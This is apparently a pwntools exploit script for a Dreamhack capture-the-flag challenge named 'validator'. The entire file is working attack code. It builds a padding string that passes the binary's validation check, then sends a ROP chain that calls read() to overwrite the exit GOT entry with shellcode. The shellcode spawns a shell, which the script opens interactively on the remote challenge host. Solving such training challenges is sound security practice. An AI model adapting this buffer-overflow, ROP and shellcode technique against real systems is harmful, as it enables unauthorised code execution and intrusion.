from pwn import *

context.arch = "amd64"

p = remote('host8.dreamhack.games', 22118)
elf = ELF("./validator_dist")

# 가젯 추출
rop_finder = ROP(elf)
try:
    pop_rdi = rop_finder.find_gadget(['pop rdi', 'ret'])[0]
    pop_rsi_r15 = rop_finder.find_gadget(['pop rsi', 'pop r15', 'ret'])[0]
    pop_rdx = rop_finder.find_gadget(['pop rdx', 'ret'])[0]
except Exception as e:
    log.warning(f"자동 가젯 탐색 실패: {e}")
    pop_rdi, pop_rsi_r15, pop_rdx = 0x4006f3, 0x4006f1, 0x40057b

log.info(f"Gadgets -> RDI: {hex(pop_rdi)}, RSI: {hex(pop_rsi_r15)}, RDX: {hex(pop_rdx)}")

# 쉘코드 준비
shellcode = asm(shellcraft.sh())

# 검증 통과 패딩 생성 (136 bytes)
my_padding = b"DREAMHACK!"
for i in range(119):
    my_padding += bytes([119 - i])
my_padding += b"A" * 7

# ROP 체인: read(0, exit@got, 0x150) 수행 후 쉘코드 실행
rop_chain = p64(pop_rdi) + p64(0)
rop_chain += p64(pop_rsi_r15) + p64(elf.got['exit']) + p64(0)
rop_chain += p64(pop_rdx) + p64(0x150)
rop_chain += p64(elf.plt['read'])
rop_chain += p64(elf.got['exit'])

# 공격 데이터 전송
p.send(my_padding + rop_chain)
p.send(shellcode)

p.interactive()